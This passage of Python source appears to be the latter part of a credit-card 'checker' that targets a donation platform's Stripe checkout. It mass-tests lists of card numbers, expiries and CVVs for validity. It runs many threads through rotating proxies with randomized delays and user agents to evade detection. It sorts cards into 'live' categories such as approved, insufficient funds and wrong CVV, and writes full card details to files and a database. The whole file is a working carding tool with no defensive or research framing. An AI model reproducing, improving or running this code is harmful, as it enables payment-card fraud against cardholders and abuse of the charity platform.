            # Payment method creation failed
            error_msg = pm_result.get('error_message', 'Unknown error')
            error_code = pm_result.get('error_code', '')
            
            if error_code == 'test_mode_live_card' or 'test' in error_msg.lower():
                result = {
                    'success': False,
                    'status': 'test_card_in_live',
                    'message': '🧪 TEST CARD IN LIVE MODE',
                    'card_data': card_data,
                    'card_last4': num[-4:],
                    'icon': '🧪'
                }
            elif 'invalid' in error_msg.lower():
                result = {
                    'success': False,
                    'status': 'invalid_card',
                    'message': f'❌ INVALID CARD: {error_msg}',
                    'card_data': card_data,
                    'card_last4': num[-4:],
                    'icon': '❌'
                }
            elif 'cvc' in error_msg.lower():
                result = {
                    'success': True,
                    'status': 'incorrect_cvv',
                    'message': '🔢 INCORRECT CVV - CARD EXISTS!',
                    'card_data': card_data,
                    'card_last4': num[-4:],
                    'icon': '🔢'
                }
            else:
                result = {
                    'success': False,
                    'status': 'payment_method_failed',
                    'message': error_msg,
                    'card_data': card_data,
                    'card_last4': num[-4:],
                    'icon': '❌'
                }
            
            self.display_result(result, thread_id)
            
            # Update proxy status
            if self.use_proxy and self.db_manager and self.current_proxy:
                if result.get('status') == 'payment_method_failed':
                    self.db_manager.mark_proxy_failed(self.current_proxy)
                else:
                    self.db_manager.mark_proxy_success(self.current_proxy)
            
            return result
        
        pm_id = pm_result['pm_id']
        card_last4 = pm_result.get('last4', num[-4:])
        card_brand = pm_result.get('brand', 'visa')
        
        # Step 7: Checkout
        checkout_result = self.checkout(cart_id, pm_id, donor_info, card_last4, card_brand, thread_id)
        checkout_result['card_data'] = card_data
        checkout_result['card_last4'] = card_last4
        
        # Update stats
        if checkout_result.get('success'):
            status = checkout_result.get('status', '')
            if status == 'insufficient_funds':
                self.stats['insufficient'] += 1
                self.stats['live'] += 1
            elif status == 'incorrect_cvv':
                self.stats['cvv_wrong'] += 1
                self.stats['live'] += 1
            elif status == 'approved':
                self.stats['approved'] += 1
                self.stats['live'] += 1
        else:
            self.stats['declined'] += 1
        
        # Update proxy status
        if self.use_proxy and self.db_manager and self.current_proxy:
            if checkout_result.get('success'):
                self.db_manager.mark_proxy_success(self.current_proxy)
            else:
                status = checkout_result.get('status', '')
                if status in ['session_failed', 'forbidden', 'rate_limited']:
                    self.db_manager.mark_proxy_failed(self.current_proxy)
                else:
                    self.db_manager.mark_proxy_success(self.current_proxy)
        
        # Save result to database
        if self.db_manager:
            self.db_manager.save_result(
                card_data,
                checkout_result.get('status', ''),
                checkout_result.get('message', ''),
                self.current_proxy or 'no_proxy'
            )
        
        # Display result
        self.display_result(checkout_result, thread_id)
        
        return checkout_result
    
    def display_result(self, result, thread_id=None):
        """Display result with FULL card details"""
        status = result.get('status', '')
        message = result.get('message', '')
        icon = result.get('icon', '⚠️')
        card_data = result.get('card_data', ('', '', '', ''))
        card_last4 = result.get('card_last4', '****')
        
        num, mm, yy, cvc = card_data
        
        # Format card nicely
        if len(num) >= 16:
            formatted_card = f"{num[:4]} {num[4:8]} {num[8:12]} {num[12:]}"
        else:
            formatted_card = num
        
        colors = {
            'approved': '\033[92m',  # Green
            'insufficient_funds': '\033[93m',  # Yellow
            'incorrect_cvv': '\033[96m',  # Cyan
            'declined': '\033[91m',  # Red
            'expired': '\033[91m',  # Red
            'invalid_card': '\033[91m',  # Red
            'test_card_in_live': '\033[91m',  # Red
        }
        
        reset = "\033[0m"
        color = colors.get(status, '\033[93m')  # Yellow for unknown
        
        thread_prefix = f"[T{thread_id}] " if thread_id is not None else ""
        
        print(f"\n{thread_prefix}" + "═" * 80)
        print(f"{color}{thread_prefix}{icon} {message}{reset}")
        print(f"{thread_prefix}   Card: {formatted_card}")
        print(f"{thread_prefix}   Expiry: {mm}/{yy}")
        print(f"{thread_prefix}   CVV: {cvc}")
        print(f"{thread_prefix}   Status: {status.upper()}")
        print(f"{thread_prefix}" + "═" * 80 + "\n")
    
    def display_stats(self):
        """Display statistics"""
        print("\n" + "═" * 80)
        print("📊 CHECKER STATISTICS")
        print("═" * 80)
        print(f"   Total Cards: {self.stats['total']}")
        print(f"   Approved: {self.stats['approved']}")
        print(f"   Insufficient Funds: {self.stats['insufficient']}")
        print(f"   Wrong CVV (Card Exists): {self.stats['cvv_wrong']}")
        print(f"   Live Cards (Total): {self.stats['live']}")
        print(f"   Declined: {self.stats['declined']}")
        print(f"   Proxy Failures: {self.stats['proxy_failures']}")
        print(f"   Retries: {self.stats['retries']}")
        
        if self.stats['total'] > 0:
            success_rate = (self.stats['live'] / self.stats['total']) * 100
            print(f"   Success Rate: {success_rate:.1f}%")
        
        print("═" * 80)

# ====================== MASS CHECKER ======================
class MassChecker:
    """Mass card checking with proxy rotation"""
    def __init__(self, db_manager, delay=3, threads=5):
        self.db_manager = db_manager
        self.delay = delay
        self.threads = min(threads, 10)
        self.results = []
        self.lock = threading.Lock()
        self.print_lock = threading.Lock()
        self.categories = {
            'approved': [],
            'insufficient_funds': [],
            'incorrect_cvv': [],
            'declined': [],
            'expired': [],
            'invalid_card': [],
            'test_card_in_live': [],
            'other': []
        }
        
    def worker(self, worker_id, card_queue, results_queue):
        """Worker thread for checking cards"""
        while True:
            try:
                card_data = card_queue.get_nowait()
            except queue.Empty:
                break
            
            # Create NEW checker for each card
            checker = GiveLivelyStripeChecker(use_proxy=True, db_manager=self.db_manager)
            
            # Test card
            result = checker.test_card(card_data, thread_id=worker_id)
            
            # Store result
            with self.lock:
                results_queue.put(result)
                # Categorize result
                status = result.get('status', 'other')
                if status in self.categories:
                    self.categories[status].append(result)
                else:
                    self.categories['other'].append(result)
            
            # Human-like delay
            time.sleep(random.uniform(self.delay * 0.5, self.delay * 1.5))
            
            card_queue.task_done()
    
    def check_cards(self, cards):
        """Check multiple cards"""
        if not cards:
            print("❌ No cards to check")
            return
        
        print(f"\n📂 Loaded {len(cards)} cards for checking")
        
        # Show proxy stats
        proxy_stats = self.db_manager.get_proxy_stats()
        print(f"📊 Proxy Stats: {proxy_stats['active']} active / {proxy_stats['total']} total")
        
        # Create queues
        card_queue = queue.Queue()
        results_queue = queue.Queue()
        
        # Add cards to queue
        for card in cards:
            card_queue.put(card)
        
        # Start worker threads
        threads = []
        print(f"🚀 Starting {self.threads} threads...")
        time.sleep(1)
        
        for i in range(self.threads):
            thread = threading.Thread(target=self.worker, args=(i+1, card_queue, results_queue))
            thread.daemon = True
            thread.start()
            threads.append(thread)
        
        # Display progress
        total_cards = len(cards)
        last_progress = 0
        
        while any(t.is_alive() for t in threads):
            checked = total_cards - card_queue.qsize()
            progress = int((checked / total_cards) * 100)
            
            if progress >= last_progress + 5 or checked == total_cards:
                with self.print_lock:
                    print(f"\r📈 Progress: {checked}/{total_cards} ({progress}%)", end='', flush=True)
                last_progress = progress
            
            time.sleep(0.5)
        
        # Final progress
        with self.print_lock:
            print(f"\r✅ Progress: {total_cards}/{total_cards} (100%) - Complete!{' ' * 20}")
        
        # Wait for completion
        for thread in threads:
            thread.join(timeout=5)
        
        # Collect results
        self.results = []
        while not results_queue.empty():
            self.results.append(results_queue.get())
        
        # Display summary and ask for details
        self.display_summary()
        self.show_category_details()
    
    def check_from_file(self, filename):
        """Check cards from file"""
        cards = []
        
        try:
            with open(filename, 'r') as f:
                for line in f:
                    line = line.strip()
                    if line:
                        cards.extend(self.parse_card_line(line))
            
            print(f"\n📂 Loaded {len(cards)} cards from {filename}")
            
        except Exception as e:
            print(f"❌ Error loading cards: {e}")
            return
        
        if not cards:
            print("❌ No valid cards found")
            return
        
        self.check_cards(cards)
    
    def parse_card_line(self, line):
        """Parse a single card line"""
        cards = []
        
        if '#' in line:
            line = line.split('#')[0].strip()
        
        if not line:
            return cards
        
        # Try different delimiters
        delimiters = ['|', ':', ';', ',', '\t']
        
        for delim in delimiters:
            if delim in line:
                parts = [p.strip() for p in line.split(delim)]
                if len(parts) >= 4:
                    num = parts[0].replace(' ', '').strip()
                    mm = parts[1].strip()
                    yy = parts[2].strip()
                    cvc = parts[3].strip()
                    
                    if num.isdigit() and len(num) >= 15 and len(num) <= 19:
                        if len(yy) == 2:
                            yy = '20' + yy
                        cards.append((num, mm, yy, cvc))
                break
        
        return cards
    
    def display_summary(self):
        """Display mass check summary"""
        print("\n" + "═" * 80)
        print("📊 MASS CHECK SUMMARY")
        print("═" * 80)
        
        live_cards = [r for r in self.results if r.get('success')]
        declined_cards = [r for r in self.results if not r.get('success')]
        
        print(f"   Total Checked: {len(self.results)}")
        print(f"\n   ✅ LIVE CARDS ({len(live_cards)}):")
        print(f"      1. Approved: {len(self.categories['approved'])}")
        print(f"      2. Insufficient Funds: {len(self.categories['insufficient_funds'])}")
        print(f"      3. Wrong CVV (Card Exists): {len(self.categories['incorrect_cvv'])}")
        
        print(f"\n   ❌ DECLINED CARDS ({len(declined_cards)}):")
        print(f"      4. Declined: {len(self.categories['declined'])}")
        print(f"      5. Expired: {len(self.categories['expired'])}")
        print(f"      6. Invalid Card: {len(self.categories['invalid_card'])}")
        print(f"      7. Test Cards: {len(self.categories['test_card_in_live'])}")
        print(f"      8. Other: {len(self.categories['other'])}")
        
        proxy_stats = self.db_manager.get_proxy_stats()
        print(f"\n   🔧 Proxy Stats: {proxy_stats['active']} active, {proxy_stats['dead']} dead")
        
        # Save results
        self.save_results_to_file()
        
        print("═" * 80)
    
    def show_category_details(self):
        """Show detailed results for selected category"""
        while True:
            print("\n📋 View Detailed Results:")
            print("  1. Approved Cards")
            print("  2. Insufficient Funds")
            print("  3. Wrong CVV (Card Exists)")
            print("  4. Declined Cards")
            print("  5. Expired Cards")
            print("  6. Invalid Cards")
            print("  7. Test Cards")
            print("  8. Other Results")
            print("  9. Exit to Main Menu")
            
            try:
                choice = input("\nSelect category (1-9): ").strip()
                if choice == '9':
                    break
                
                category_map = {
                    '1': 'approved',
                    '2': 'insufficient_funds',
                    '3': 'incorrect_cvv',
                    '4': 'declined',
                    '5': 'expired',
                    '6': 'invalid_card',
                    '7': 'test_card_in_live',
                    '8': 'other'
                }
                
                if choice in category_map:
                    category = category_map[choice]
                    self.display_category_details(category)
                else:
                    print("❌ Invalid choice")
                    
            except KeyboardInterrupt:
                print("\n⏹️  Returning to menu...")
                break
            except Exception as e:
                print(f"❌ Error: {e}")
    
    def display_category_details(self, category):
        """Display detailed results for a category"""
        cards = self.categories.get(category, [])
        
        if not cards:
            print(f"\n📭 No {category.replace('_', ' ').title()} cards found")
            return
        
        category_names = {
            'approved': '✅ APPROVED CARDS',
            'insufficient_funds': '💰 INSUFFICIENT FUNDS',
            'incorrect_cvv': '🔢 WRONG CVV (CARD EXISTS)',
            'declined': '❌ DECLINED CARDS',
            'expired': '📅 EXPIRED CARDS',
            'invalid_card': '❌ INVALID CARDS',
            'test_card_in_live': '🧪 TEST CARDS',
            'other': '⚠️ OTHER RESULTS'
        }
        
        print(f"\n" + "═" * 80)
        print(f"{category_names.get(category, category.upper())} ({len(cards)})")
        print("═" * 80)
        
        for i, result in enumerate(cards, 1):
            card_data = result.get('card_data', ('', '', '', ''))
            num, mm, yy, cvc = card_data
            message = result.get('message', '')
            status = result.get('status', '')
            
            # Format card
            if len(num) >= 16:
                formatted_card = f"{num[:4]} {num[4:8]} {num[8:12]} {num[12:]}"
            else:
                formatted_card = num
            
            print(f"\n  {i}. {formatted_card} | {mm}/{yy} | {cvc}")
            print(f"     Status: {status.upper()} - {message}")
        
        print("\n" + "═" * 80)
        
        # Save this category to file
        self.save_category_to_file(category)
    
    def save_results_to_file(self):
        """Save all results to file"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"results_{timestamp}.txt"
        
        with open(filename, 'w') as f:
            f.write("CARD CHECKER RESULTS\n")
            f.write(f"Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"Total Cards: {len(self.results)}\n")
            f.write("=" * 60 + "\n\n")
            
            # Write by category
            for category, cards in self.categories.items():
                if cards:
                    f.write(f"\n{category.upper()} ({len(cards)}):\n")
                    f.write("-" * 40 + "\n")
                    for result in cards:
                        card_data = result.get('card_data', ('', '', '', ''))
                        num, mm, yy, cvc = card_data
                        message = result.get('message', '')
                        f.write(f"{num}|{mm}|{yy}|{cvc} - {message}\n")
        
        print(f"📄 All results saved to: {filename}")
    
    def save_category_to_file(self, category):
        """Save specific category to file"""
        cards = self.categories.get(category, [])
        if not cards:
            return
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"{category}_{timestamp}.txt"
        
        with open(filename, 'w') as f:
            f.write(f"{category.upper()} CARDS\n")
            f.write(f"Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"Count: {len(cards)}\n")
            f.write("=" * 60 + "\n\n")
            
            for result in cards:
                card_data = result.get('card_data', ('', '', '', ''))
                num, mm, yy, cvc = card_data
                message = result.get('message', '')
                f.write(f"{num}|{mm}|{yy}|{cvc} - {message}\n")
        
        print(f"📄 {category} results saved to: {filename}")

# ====================== MAIN FUNCTIONS ======================
def main():
    """Main menu"""
    db = DatabaseManager()
    
    print("\n" + "═" * 80)
    print("🎯 GIVELIVELY STRIPE CARD CHECKER v4.0")
    print("   Features: SSL Fingerprinting • Rotating UAs • Full Card Display • Category View")
    print("═" * 80)
    
    while True:
        print("\n📋 MAIN MENU:")
        print("   1. Single Card Check")
        print("   2. Mass Check (Console Input)")
        print("   3. Mass Check from File")
        print("   4. Manage Proxies")
        print("   5. View Statistics")
        print("   6. Exit")
        
        choice = input("\nSelect option (1-6): ").strip()
        
        if choice == '1':
            single_check(db)
        elif choice == '2':
            mass_check_console(db)
        elif choice == '3':
            mass_check_file(db)
        elif choice == '4':
            proxy_manager(db)
        elif choice == '5':
            view_statistics(db)
        elif choice == '6':
            print("\n👋 Exiting...")
            break
        else:
            print("❌ Invalid choice")

def single_check(db):
    """Single card check"""
    print("\n" + "═" * 80)
    print("💳 SINGLE CARD CHECK")
    print("═" * 80)
    
    proxy_stats = db.get_proxy_stats()
    if proxy_stats['active'] == 0:
        print("⚠️  No active proxies in database!")
        add_now = input("Add proxies now? (y/n): ").lower()
        if add_now == 'y':
            proxy_manager(db)
            proxy_stats = db.get_proxy_stats()
    
    print(f"\n📊 Active Proxies: {proxy_stats['active']}")
    
    while True:
        card_input = input("\nEnter card (num|mm|yy|cvv): ").strip()
        
        if not card_input:
            print("❌ No input provided")
            continue
        
        try:
            card_data = parse_single_card(card_input)
            if card_data:
                num, mm, yy, cvc = card_data
                print(f"\n✅ Card loaded: {num[:4]} {num[4:8]} {num[8:12]} {num[12:]} | {mm}/{yy} | {cvc}")
                break
            else:
                print("❌ Invalid format. Use: 4242424242424242|12|2025|123")
                continue
            
        except Exception as e:
            print(f"❌ Error: {e}")
            continue
    
    print("\n🚀 STARTING TEST...")
    checker = GiveLivelyStripeChecker(use_proxy=True, db_manager=db)
    result = checker.test_card(card_data)
    
    checker.display_stats()

def parse_single_card(card_input):
    """Parse a single card input"""
    delimiters = ['|', ':', ';', ',', '\t']
    
    for delim in delimiters:
        if delim in card_input:
            parts = [p.strip() for p in card_input.split(delim)]
            if len(parts) >= 4:
                num = parts[0].replace(' ', '').strip()
                mm = parts[1].strip()
                yy = parts[2].strip()
                cvc = parts[3].strip()
                
                if num.isdigit() and len(num) >= 15 and len(num) <= 19:
                    if len(yy) == 2:
                        yy = '20' + yy
                    return (num, mm, yy, cvc)
    
    return None

def mass_check_console(db):
    """Mass check from console input"""
    print("\n" + "═" * 80)
    print("📝 MASS CHECK - CONSOLE INPUT")
    print("═" * 80)
    
    proxy_stats = db.get_proxy_stats()
    if proxy_stats['active'] == 0:
        print("❌ No active proxies in database!")
        print("Please add proxies first (Option 4)")
        return
    
    print(f"📊 Available Proxies: {proxy_stats['active']}")
    print("\n📝 Enter cards (one per line, format: num|mm|yy|cvv)")
    print("   Commands: 'done' to finish, 'clear' to start over, 'list' to show cards")
    
    cards = []
    mass_checker = MassChecker(db_manager=db, delay=3, threads=5)
    
    while True:
        try:
            line = input("\nCard: ").strip()
            
            if line.lower() == 'done':
                break
            elif line.lower() == 'clear':
                cards = []
                print("✓ Cleared all cards")
                continue
            elif line.lower() == 'list':
                print(f"\n📋 Current cards ({len(cards)}):")
                for i, card in enumerate(cards, 1):
                    num, mm, yy, cvc = card
                    print(f"  {i}. {num[:4]} {num[4:8]} {num[8:12]} {num[12:]} | {mm}/{yy} | {cvc}")
                continue
            
            parsed_cards = mass_checker.parse_card_line(line)
            if parsed_cards:
                for card in parsed_cards:
                    cards.append(card)
                    num, mm, yy, cvc = card
                    print(f"✓ Added: {num[:4]} {num[4:8]} {num[8:12]} {num[12:]} | {mm}/{yy} | {cvc}")
            else:
                print("❌ Invalid format. Use: 4242424242424242|12|2025|123")
                
        except KeyboardInterrupt:
            print("\n\n⚠️  Cancelled")
            return
        except Exception as e:
            print(f"❌ Error: {e}")
            continue
    
    if not cards:
        print("❌ No cards to check!")
        return
    
    print(f"\n✅ Total cards to check: {len(cards)}")
    
    try:
        delay = float(input("Delay between checks (seconds, default 3): ").strip() or "3")
    except:
        delay = 3
    
    try:
        threads = int(input("Number of threads (1-10, default 5): ").strip() or "5")
        threads = max(1, min(10, threads))
    except:
        threads = 5
    
    mass_checker.delay = delay
    mass_checker.threads = threads
    
    print(f"\n⚙️  Settings:")
    print(f"   Cards: {len(cards)}")
    print(f"   Delay: {delay} seconds")
    print(f"   Threads: {threads}")
    print(f"   Proxies: {proxy_stats['active']} active")
    
    confirm = input("\nStart checking? (y/n): ").lower()
    if confirm != 'y':
        print("Cancelled")
        return
    
    mass_checker.check_cards(cards)

def mass_check_file(db):
    """Mass check from file"""
    print("\n" + "═" * 80)
    print("📂 MASS CHECK - FILE INPUT")
    print("═" * 80)
    
    proxy_stats = db.get_proxy_stats()
    if proxy_stats['active'] == 0:
        print("❌ No active proxies in database!")
        print("Please add proxies first (Option 4)")
        return
    
    print(f"📊 Available Proxies: {proxy_stats['active']}")
    
    filename = input("\nEnter cards file name: ").strip()
    if not os.path.exists(filename):
        print(f"❌ File not found: {filename}")
        return
    
    try:
        delay = float(input("Delay between checks (seconds, default 3): ").strip() or "3")
    except:
        delay = 3
    
    try:
        threads = int(input("Number of threads (1-10, default 5): ").strip() or "5")
        threads = max(1, min(10, threads))
    except:
        threads = 5
    
    print(f"\n⚙️  Settings:")
    print(f"   Delay: {delay} seconds")
    print(f"   Threads: {threads}")
    print(f"   Proxies: {proxy_stats['active']} active")
    
    confirm = input("\nStart checking? (y/n): ").lower()
    if confirm != 'y':
        print("Cancelled")
        return
    
    mass_checker = MassChecker(db_manager=db, delay=delay, threads=threads)
    mass_checker.check_from_file(filename)

def proxy_manager(db):
    """Proxy management"""
    print("\n" + "═" * 80)
    print("🔧 PROXY MANAGER")
    print("═" * 80)
    
    while True:
        proxy_stats = db.get_proxy_stats()
        print(f"\n📊 Proxy Status: {proxy_stats['active']} active, {proxy_stats['dead']} dead, {proxy_stats['total']} total")
        
        print("\nProxy Options:")
        print("   1. Add single proxy")
        print("   2. Add multiple proxies (console input)")
        print("   3. Import proxies from file")
        print("   4. Test all proxies")
        print("   5. Clear dead proxies")
        print("   6. View all proxies")
        print("   7. Back to main")
        
        choice = input("\nSelect option (1-7): ").strip()
        
        if choice == '1':
            proxy = input("Enter proxy (ip:port:user:pass OR ip:port): ").strip()
            if db.add_proxy(proxy):
                print(f"✅ Proxy added: {proxy}")
            else:
                print(f"❌ Failed to add proxy (maybe duplicate)")
                
        elif choice == '2':
            add_proxies_console(db)
                
        elif choice == '3':
            filename = input("Enter proxy file name: ").strip()
            if os.path.exists(filename):
                proxies = []
                with open(filename, 'r') as f:
                    for line in f:
                        line = line.strip()
                        if line and not line.startswith('#'):
                            proxies.append(line)
                
                added = db.add_proxies_bulk(proxies)
                print(f"✅ Added {added} proxies from {filename}")
            else:
                print(f"❌ File not found: {filename}")
                
        elif choice == '4':
            test_proxies(db)
                
        elif choice == '5':
            conn = sqlite3.connect('checker.db')
            cursor = conn.cursor()
            cursor.execute('DELETE FROM proxies WHERE status = "dead"')
            deleted = cursor.rowcount
            conn.commit()
            conn.close()
            print(f"✅ Removed {deleted} dead proxies")
                
        elif choice == '6':
            view_all_proxies(db)
                
        elif choice == '7':
            break
        else:
            print("❌ Invalid choice")

def add_proxies_console(db):
    """Add multiple proxies from console input"""
    print("\n📝 Enter proxies (one per line, format: ip:port:user:pass OR ip:port)")
    print("   Commands: 'done' to finish, 'clear' to start over, 'list' to show proxies")
    
    proxies = []
    
    while True:
        try:
            line = input("\nProxy: ").strip()
            
            if line.lower() == 'done':
                break
            elif line.lower() == 'clear':
                proxies = []
                print("✓ Cleared all proxies")
                continue
            elif line.lower() == 'list':
                print(f"\n📋 Current proxies ({len(proxies)}):")
                for i, proxy in enumerate(proxies, 1):
                    print(f"  {i}. {proxy}")
                continue
            
            if ':' in line:
                parts = line.split(':')
                if len(parts) == 2 or len(parts) == 4:
                    proxies.append(line)
                    print(f"✓ Added: {line}")
                else:
                    print("❌ Invalid format. Use: ip:port OR ip:port:user:pass")
            else:
                print("❌ Invalid format. Use: ip:port OR ip:port:user:pass")
                
        except KeyboardInterrupt:
            print("\n\n⚠️  Cancelled")
            return
        except Exception as e:
            print(f"❌ Error: {e}")
            continue
    
    if not proxies:
        print("❌ No proxies to add!")
        return
    
    print(f"\n✅ Total proxies to add: {len(proxies)}")
    
    confirm = input("Add these proxies to database? (y/n): ").lower()
    if confirm != 'y':
        print("Cancelled")
        return
    
    added = db.add_proxies_bulk(proxies)
    print(f"✅ Added {added} proxies to database")

def test_proxies(db):
    """Test all proxies"""
    print("\n🧪 TESTING PROXIES...")
    
    conn = sqlite3.connect('checker.db')
    cursor = conn.cursor()
    cursor.execute('SELECT proxy FROM proxies WHERE status = "active"')
    proxies = cursor.fetchall()
    conn.close()
    
    if not proxies:
        print("No proxies to test")
        return
    
    working = 0
    dead = 0
    
    for proxy_tuple in proxies:
        proxy = proxy_tuple[0]
        print(f"\nTesting: {proxy}")
        
        try:
            if ':' in proxy:
                parts = proxy.split(':')
                if len(parts) == 4:
                    ip, port, user, password = parts
                    proxy_url = f'http://{user}:{password}@{ip}:{port}'
                elif len(parts) == 2:
                    ip, port = parts
                    proxy_url = f'http://{ip}:{port}'
                else:
                    print(f"❌ Invalid format")
                    dead += 1
                    continue
                
                proxies_dict = {'http': proxy_url, 'https': proxy_url}
                
                # Test with browser-like headers
                headers = {'User-Agent': get_random_user_agent()}
                response = requests.get('http://httpbin.org/ip', 
                                      headers=headers,
                                      proxies=proxies_dict, 
                                      timeout=10)
                
                if response.status_code == 200:
                    print(f"✅ Working")
                    working += 1
                else:
                    print(f"❌ Failed: HTTP {response.status_code}")
                    dead += 1
                    db.mark_proxy_failed(proxy)
            else:
                print(f"❌ Invalid format")
                dead += 1
                
        except Exception as e:
            print(f"❌ Error: {e}")
            dead += 1
            db.mark_proxy_failed(proxy)
        
        time.sleep(0.5)
    
    print(f"\n📊 Test Results: {working} working, {dead} dead")

def view_all_proxies(db):
    """View all proxies"""
    conn = sqlite3.connect('checker.db')
    cursor = conn.cursor()
    cursor.execute('''
        SELECT proxy, status, last_used, success_count, fail_count 
        FROM proxies 
        ORDER BY status, last_used DESC
    ''')
    
    proxies = cursor.fetchall()
    conn.close()
    
    if not proxies:
        print("No proxies in database")
        return
    
    print("\n" + "═" * 80)
    print("📋 ALL PROXIES")
    print("═" * 80)
    
    for proxy in proxies:
        status_icon = "✅" if proxy[1] == 'active' else "❌"
        last_used = proxy[2] or "Never"
        success = proxy[3] or 0
        fails = proxy[4] or 0
        success_rate = (success / (success + fails + 1)) * 100
        
        print(f"\n{status_icon} {proxy[0]}")
        print(f"   Status: {proxy[1]}")
        print(f"   Last Used: {last_used}")
        print(f"   Success: {success}, Fails: {fails}")
        print(f"   Success Rate: {success_rate:.1f}%")
    
    print("═" * 80)

def view_statistics(db):
    """View statistics"""
    print("\n" + "═" * 80)
    print("📊 STATISTICS")
    print("═" * 80)
    
    # Proxy stats
    proxy_stats = db.get_proxy_stats()
    print(f"\n🔧 Proxy Statistics:")
    print(f"   Total Proxies: {proxy_stats['total']}")
    print(f"   Active Proxies: {proxy_stats['active']}")
    print(f"   Dead Proxies: {proxy_stats['dead']}")
    
    # Results stats
    conn = sqlite3.connect('checker.db')
    cursor = conn.cursor()
    
    cursor.execute('SELECT COUNT(*) FROM results')
    total_checks = cursor.fetchone()[0]
    
    cursor.execute('SELECT COUNT(*) FROM results WHERE status = "approved"')
    approved = cursor.fetchone()[0]
    
    cursor.execute('SELECT COUNT(*) FROM results WHERE status = "insufficient_funds"')
    insufficient = cursor.fetchone()[0]
    
    cursor.execute('SELECT COUNT(*) FROM results WHERE status = "incorrect_cvv"')
    wrong_cvv = cursor.fetchone()[0]
    
    cursor.execute('SELECT COUNT(*) FROM results WHERE status = "declined"')
    declined = cursor.fetchone()[0]
    
    conn.close()
    
    print(f"\n💳 Check Statistics:")
    print(f"   Total Checks: {total_checks}")
    print(f"   Approved: {approved}")
    print(f"   Insufficient Funds: {insufficient}")
    print(f"   Wrong CVV (Card Exists): {wrong_cvv}")
    print(f"   Declined: {declined}")
    
    if total_checks > 0:
        success_rate = ((approved + insufficient + wrong_cvv) / total_checks) * 100
        print(f"   Success Rate: {success_rate:.1f}%")
    
    print("═" * 80)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n⚠️  Interrupted by user")
    except Exception as e:
        print(f"\n❌ Error: {e}")
        import traceback
        traceback.print_exc()
